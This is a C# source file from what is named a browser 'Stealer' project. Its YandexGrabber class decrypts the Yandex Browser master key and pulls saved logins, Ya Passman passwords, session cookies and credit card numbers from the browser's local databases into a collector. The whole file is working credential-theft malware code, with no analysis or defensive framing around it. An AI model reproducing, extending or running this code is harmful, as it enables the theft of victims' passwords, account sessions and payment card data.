using System.Security.Cryptography;
using System.Text;
using Microsoft.Data.Sqlite;

namespace WallSight.Stealer.Core.Browsers;

public static class YandexGrabber
{
    public static void Extract()
    {
        string profilePath = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
            "Yandex\\YandexBrowser\\User Data"
        );

        if (!Directory.Exists(profilePath))
            return;

        string localStatePath = Path.Combine(profilePath, "Local State");
        if (!File.Exists(localStatePath))
        {
            Collector.YandexErrors.Add($"Local State not found: {localStatePath}");
            return;
        }

        try
        {
            string? encryptedKeyB64 = BrowserGrabberCore.ReadEncryptedKey(localStatePath);
            if (string.IsNullOrEmpty(encryptedKeyB64))
            {
                Collector.YandexErrors.Add("Encrypted key is empty or null.");
                return;
            }

            const int DPAPIPrefixLen = 5;

            byte[] encryptedKey = Convert.FromBase64String(encryptedKeyB64);
            string prefix = Encoding.ASCII.GetString(
                encryptedKey,
                0,
                Math.Min(DPAPIPrefixLen, encryptedKey.Length)
            );

            if (!prefix.StartsWith("DPAPI"))
            {
                Collector.YandexErrors.Add("Master key doesn't have DPAPI prefix");
                return;
            }

            byte[]? masterKey = BrowserGrabberCore.DecryptMasterKeyV10(encryptedKey);
            if (masterKey == null || masterKey.Length == 0)
            {
                Collector.YandexErrors.Add("Failed to obtain master key.");
                return;
            }

            var dbFiles = new List<string>();
            try
            {
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Login Data", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Ya Passman Data", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Cookies", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Web Data", SearchOption.AllDirectories)
                );
            }
            catch (Exception ex)
            {
                Collector.YandexErrors.Add($"Error scanning directory: {ex.Message}");
                return;
            }

            foreach (var filePath in dbFiles.Distinct())
            {
                string dbType = Path.GetFileName(filePath);
                try
                {
                    switch (dbType)
                    {
                        case "Login Data":
                            ProcessLoginData(filePath, masterKey);
                            break;
                        case "Ya Passman Data":
                            ProcessYaPassmanData(filePath, masterKey);
                            break;
                        case "Cookies":
                            ProcessCookies(filePath, masterKey);
                            break;
                        case "Web Data":
                            ProcessWebData(filePath, masterKey);
                            break;
                    }
                }
                catch (Exception ex)
                {
                    Collector.YandexErrors.Add($"Error processing {dbType}: {ex.Message}");
                }
            }
        }
        catch (Exception ex)
        {
            Collector.YandexErrors.Add($"Unexpected error in Extract: {ex.Message}");
        }
    }

    // ---------- Login Data ----------
    private static void ProcessLoginData(string dbPath, byte[] masterKey)
    {
        string tempDb = BrowserGrabberCore.CopyDatabaseToTemp(dbPath, "LoginData");
        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb}");
            conn.Open();

            using var cmd = conn.CreateCommand();
            cmd.CommandText = "SELECT action_url, username_value, password_value FROM logins";
            using var reader = cmd.ExecuteReader();

            while (reader.Read())
            {
                try
                {
                    string url = reader.GetString(0);
                    string username = reader.GetString(1);
                    byte[] encrypted = (byte[])reader.GetValue(2);
                    string password = BrowserGrabberCore.DecryptValue(encrypted, masterKey);
                    Collector.YandexLoginData.Add(new YandexLoginData(url, username, password));
                }
                catch (Exception ex)
                {
                    Collector.YandexErrors.Add($"Login Data row error: {ex.Message}");
                }
            }
        }
        finally
        {
            TryDelete(tempDb);
        }
    }

    // ---------- Ya Passman Data ----------
    private static void ProcessYaPassmanData(string dbPath, byte[] masterKey)
    {
        string tempDb = BrowserGrabberCore.CopyDatabaseToTemp(dbPath, "YaPassman");
        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb}");
            conn.Open();

            using var checkCmd = conn.CreateCommand();
            checkCmd.CommandText = "SELECT sealed_key FROM active_keys";
            var sealedK = checkCmd.ExecuteScalar() as string;
            if (!string.IsNullOrEmpty(sealedK))
            {
                Collector.YandexErrors.Add("Yandex master password is set, skipping Ya Passman.");
                return;
            }

            byte[] dataKey = null;
            using var keyCmd = conn.CreateCommand();
            keyCmd.CommandText = "SELECT value FROM meta WHERE key = 'local_encryptor_data'";
            if (keyCmd.ExecuteScalar() is byte[] blob)
            {
                dataKey = DecryptYandexIntermediateKey(blob, masterKey);
                if (dataKey == null || dataKey.Length != 32)
                {
                    Collector.YandexErrors.Add("Failed to derive Yandex data key.");
                    return;
                }
            }
            else
            {
                Collector.YandexErrors.Add("local_encryptor_data not found in meta.");
                return;
            }

            using var cmd = conn.CreateCommand();
            cmd.CommandText =
                @"
                    SELECT origin_url, username_element, username_value, password_element, signon_realm, password_value, encryption_key_id
                    FROM logins";
            using var reader = cmd.ExecuteReader();

            while (reader.Read())
            {
                try
                {
                    string originUrl = reader.GetString(0);
                    string usernameElem = reader.GetString(1);
                    string usernameVal = reader.GetString(2);
                    string passwordElem = reader.GetString(3);
                    string signonRealm = reader.GetString(4);
                    byte[] encrypted = (byte[])reader.GetValue(5);
                    string encryptionKeyId = reader.IsDBNull(6) ? null : reader.GetString(6);

                    var aadOptions = new List<byte[]>
                    {
                        ComputeYandexLoginAAD(
                            originUrl,
                            usernameElem,
                            usernameVal,
                            passwordElem,
                            signonRealm
                        ),
                        ComputeYandexLoginAAD(
                            "",
                            usernameElem,
                            usernameVal,
                            passwordElem,
                            signonRealm
                        ),
                        BrowserGrabberCore.ComputeSha1Hash(Encoding.UTF8.GetBytes(signonRealm)),
                    };

                    if (!string.IsNullOrEmpty(encryptionKeyId))
                    {
                        byte[] keyIdBytes = Encoding.UTF8.GetBytes(encryptionKeyId);
                        var baseAad = ComputeYandexLoginAAD(
                            originUrl,
                            usernameElem,
                            usernameVal,
                            passwordElem,
                            signonRealm
                        );
                        var combined = new byte[baseAad.Length + keyIdBytes.Length];
                        Array.Copy(baseAad, 0, combined, 0, baseAad.Length);
                        Array.Copy(keyIdBytes, 0, combined, baseAad.Length, keyIdBytes.Length);
                        aadOptions.Add(combined);
                        aadOptions.Add(BrowserGrabberCore.ComputeSha1Hash(keyIdBytes));
                    }

                    string password = null;
                    foreach (var aad in aadOptions)
                    {
                        password = DecryptValueWithAAD(encrypted, dataKey, aad);
                        if (password != null)
                            break;
                    }

                    if (password != null)
                        Collector.YandexLoginData.Add(
                            new YandexLoginData(originUrl, usernameVal, password)
                        );
                }
                catch (Exception ex)
                {
                    Collector.YandexErrors.Add($"Ya Passman row error: {ex.Message}");
                }
            }
        }
        catch (Exception ex)
        {
            Collector.YandexErrors.Add($"Ya Passman error: {ex.Message}");
        }
        finally
        {
            TryDelete(tempDb);
        }
    }

    // ---------- Cookies ----------
    private static void ProcessCookies(string dbPath, byte[] masterKey)
    {
        string tempDb = BrowserGrabberCore.CopyDatabaseToTemp(dbPath, "Cookies");
        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb}");
            conn.Open();

            using var cmd = conn.CreateCommand();
            cmd.CommandText =
                "SELECT host_key, name, encrypted_value, path, expires_utc FROM cookies";
            using var reader = cmd.ExecuteReader();

            while (reader.Read())
            {
                try
                {
                    string domain = reader.GetString(0);
                    string cookieName = reader.GetString(1);
                    byte[] encrypted = (byte[])reader.GetValue(2);

                    // Расшифровка возвращает байты, чтобы корректно отрезать бинарный префикс
                    byte[] plain = BrowserGrabberCore.DecryptValueBytes(encrypted, masterKey);
                    if (plain == null)
                        continue;

                    // Chrome 130+ (schema >= 24) префиксует значение SHA256(host_key)
                    plain = StripCookieHash(plain, domain);

                    string value = Encoding.UTF8.GetString(plain);
                    string path = reader.GetString(3);
                    DateTime expires = DateTime.FromFileTimeUtc(reader.GetInt64(4));

                    Collector.YandexCookies.Add(
                        new YandexCookies(domain, cookieName, value, path, expires)
                    );
                }
                catch (Exception ex)
                {
                    Collector.YandexErrors.Add($"Cookie row error: {ex.Message}");
                }
            }
        }
        catch (Exception ex)
        {
            Collector.YandexErrors.Add($"Cookies error: {ex.Message}");
        }
        finally
        {
            TryDelete(tempDb);
        }
    }

    /// <summary>
    /// Удаляет 32-байтовый SHA256(host_key) префикс из расшифрованного значения куки.
    /// Chrome 130+ / Chromium schema v24+ добавляет его перед шифрованием.
    /// Если префикс не совпадает — значение возвращается без изменений.
    /// </summary>
    private static byte[] StripCookieHash(byte[] value, string hostKey)
    {
        if (value == null || value.Length < SHA256.HashSizeInBytes)
            return value;

        byte[] hash = SHA256.HashData(Encoding.UTF8.GetBytes(hostKey));

        for (int i = 0; i < SHA256.HashSizeInBytes; i++)
        {
            if (value[i] != hash[i])
                return value;
        }

        byte[] stripped = new byte[value.Length - SHA256.HashSizeInBytes];
        Array.Copy(value, SHA256.HashSizeInBytes, stripped, 0, stripped.Length);
        return stripped;
    }

    // ---------- Web Data (кредитные карты) ----------
    private static void ProcessWebData(string dbPath, byte[] masterKey)
    {
        string tempDb = BrowserGrabberCore.CopyDatabaseToTemp(dbPath, "WebData");
        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb}");
            conn.Open();

            using var cmd = conn.CreateCommand();
            cmd.CommandText =
                "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards";
            using var reader = cmd.ExecuteReader();

            while (reader.Read())
            {
                try
                {
                    string nameOnCard = reader.GetString(0);
                    string expMonth = reader.GetString(1);
                    string expYear = reader.GetString(2);
                    byte[] encrypted = (byte[])reader.GetValue(3);
                    string cardNumber = BrowserGrabberCore.DecryptValue(encrypted, masterKey);
                    Collector.YandexCards.Add(
                        new YandexCards(nameOnCard, cardNumber, expMonth, expYear)
                    );
                }
                catch (Exception ex)
                {
                    Collector.YandexErrors.Add($"Web Data row error: {ex.Message}");
                }
            }
        }
        catch (Exception ex)
        {
            Collector.YandexErrors.Add($"Web Data error: {ex.Message}");
        }
        finally
        {
            TryDelete(tempDb);
        }
    }

    // ---------- Yandex AAD helpers ----------

    private static string DecryptValueWithAAD(byte[] encrypted, byte[] key, byte[] aad)
    {
        const int nonceSize = 12;
        const int tagSize = 16;
        const int versionHeaderSize = 3;

        if (encrypted == null || encrypted.Length < nonceSize + tagSize)
            return null;

        foreach (int offset in new[] { 0, versionHeaderSize })
        {
            try
            {
                if (offset == versionHeaderSize)
                {
                    if (
                        encrypted.Length < versionHeaderSize
                        || encrypted[0] != 0x76
                        || encrypted[1] != 0x31
                        || (encrypted[2] != 0x30 && encrypted[2] != 0x31)
                    )
                        continue;
                }

                if (encrypted.Length < offset + nonceSize + tagSize)
                    continue;

                byte[] nonce = new byte[nonceSize];
                Array.Copy(encrypted, offset, nonce, 0, nonceSize);

                byte[] tag = new byte[tagSize];
                Array.Copy(encrypted, encrypted.Length - tagSize, tag, 0, tagSize);

                int cipherLen = encrypted.Length - offset - nonceSize - tagSize;
                if (cipherLen <= 0)
                    continue;

                byte[] ciphertext = new byte[cipherLen];
                Array.Copy(encrypted, offset + nonceSize, ciphertext, 0, cipherLen);

                byte[] plain = new byte[cipherLen];
                using var aes = new AesGcm(key, tagSize);
                aes.Decrypt(nonce, ciphertext, tag, plain, aad);

                return Encoding.UTF8.GetString(plain);
            }
            catch { }
        }
        return null;
    }

    private static byte[] DecryptYandexIntermediateKey(byte[] encrypted, byte[] masterKey)
    {
        byte[] prefix = Encoding.ASCII.GetBytes("v10");
        int idx = BrowserGrabberCore.IndexOf(encrypted, prefix);
        if (idx < 0)
            throw new InvalidDataException("v10 marker not found in local_encryptor_data.");

        int start = idx + prefix.Length;
        const int blobLen = 96;
        if (encrypted.Length < start + blobLen)
            throw new InvalidDataException("Encrypted intermediate key truncated.");

        byte[] encryptedBlock = new byte[blobLen];
        Array.Copy(encrypted, start, encryptedBlock, 0, blobLen);

        byte[] plaintext = DecryptAesGcmNoAad(encryptedBlock, masterKey);
        if (plaintext == null)
            throw new CryptographicException("AES-GCM decryption failed for intermediate key.");

        byte[] expectedSig = { 0x08, 0x01, 0x12, 0x20 };
        if (
            plaintext.Length < expectedSig.Length
            || !plaintext.Take(expectedSig.Length).SequenceEqual(expectedSig)
        )
            throw new InvalidDataException("Invalid protobuf signature on decrypted key.");

        int keyStart = expectedSig.Length;
        if (plaintext.Length < keyStart + 32)
            throw new InvalidDataException("Decrypted intermediate key shorter than 32 bytes.");

        byte[] dataKey = new byte[32];
        Array.Copy(plaintext, keyStart, dataKey, 0, 32);
        return dataKey;
    }

    private static byte[] DecryptAesGcmNoAad(byte[] encryptedBlock, byte[] key)
    {
        const int nonceSize = 12;
        const int tagSize = 16;
        try
        {
            if (encryptedBlock.Length != nonceSize + 68 + tagSize)
                return null;

            byte[] nonce = new byte[nonceSize];
            Array.Copy(encryptedBlock, 0, nonce, 0, nonceSize);
            byte[] tag = new byte[tagSize];
            Array.Copy(encryptedBlock, encryptedBlock.Length - tagSize, tag, 0, tagSize);
            int cipherLen = encryptedBlock.Length - nonceSize - tagSize;
            byte[] ciphertext = new byte[cipherLen];
            Array.Copy(encryptedBlock, nonceSize, ciphertext, 0, cipherLen);

            byte[] plain = new byte[cipherLen];
            using var aes = new AesGcm(key, tagSize);
            aes.Decrypt(nonce, ciphertext, tag, plain);
            return plain;
        }
        catch
        {
            return null;
        }
    }

    private static byte[] ComputeYandexLoginAAD(
        string originUrl,
        string usernameElement,
        string usernameValue,
        string passwordElement,
        string signonRealm
    )
    {
        using var ms = new MemoryStream();
        using var writer = new BinaryWriter(ms);

        writer.Write(Encoding.UTF8.GetBytes(originUrl));
        writer.Write((byte)0);
        writer.Write(Encoding.UTF8.GetBytes(usernameElement));
        writer.Write((byte)0);
        writer.Write(Encoding.UTF8.GetBytes(usernameValue));
        writer.Write((byte)0);
        writer.Write(Encoding.UTF8.GetBytes(passwordElement));
        writer.Write((byte)0);
        writer.Write(Encoding.UTF8.GetBytes(signonRealm));

        byte[] data = ms.ToArray();
        using var sha1 = SHA1.Create();
        return sha1.ComputeHash(data);
    }

    private static void TryDelete(string path)
    {
        try
        {
            File.Delete(path);
        }
        catch { }
    }
}
